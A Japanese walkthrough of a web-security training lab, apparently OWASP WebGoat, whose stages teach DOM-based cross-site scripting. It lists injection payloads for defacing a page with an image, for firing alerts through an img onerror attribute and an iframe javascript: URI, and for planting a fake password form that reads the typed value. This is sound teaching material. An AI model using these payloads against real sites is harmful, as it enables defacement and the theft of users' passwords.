# 問題
## Stage1
あなたの使命は指定の画像を使用してこのウェブサイトを改ざんすることです。

## Stage2
imageタグを使用してJavaScriptアラートを作成してください。`<img onerror ...` 攻撃のみが認識されます。

## Stage3
IFRAMEタグを使用してJavaScriptアラートを作成します。

## Stage4
のログインフォームを作成します。次のHTMLを入力してください。
`Please enter your password:<BR><input type = "password" name="pass"/><button onClick="javascript:alert('I have your password: ' + pass.value);">Submit</button><BR><BR><BR><BR><BR><BR><BR><BR> <BR><BR><BR><BR><BR><BR><BR><BR>"`

## Stage5
サーバ側資材変更のため割愛します。

# 解決方法
## Stage1
1. Enter your nameのテキストボックスに文字を入れるとDOM操作で上部に文字が表示されます。
1. 文字ではなく次のHTMLタグを入力してください。`<IMG SRC="images/logos/owasp.jpg"/>`
1. 入力が終わるとDOM操作されインラインで画像が表示されます。
1. Submit Solution をクリックしてください。

## Stage2
1. Enter your name次のHTMLタグを入力してください。`<img src=x onerror=;;alert('XSS') />`
1. 入力が終わるとJavaScriptアラートが表示されます。
1. OK ⇒ Submit Solution をクリックしてください。

## Stage3
1. Enter your name次のHTMLタグを入力してください。`<IFRAME SRC="javascript:alert('XSS');"></IFRAME>`
1. 入力が終わるとJavaScriptアラートが表示されます。
1. OK ⇒ Submit Solution をクリックしてください。

## Stage4
1. Enter your name次のHTMLタグを入力してください。`Please enter your password:<BR><input type = "password" name="pass"/><button onClick="javascript:alert('I have your password: ' + pass.value);">Submit</button><BR><BR><BR><BR><BR><BR><BR><BR> <BR><BR><BR><BR><BR><BR><BR><BR>`
1. 入力が終わるとJavaScriptアラートが表示されます。
1. OK ⇒ Submit Solution をクリックしてください。

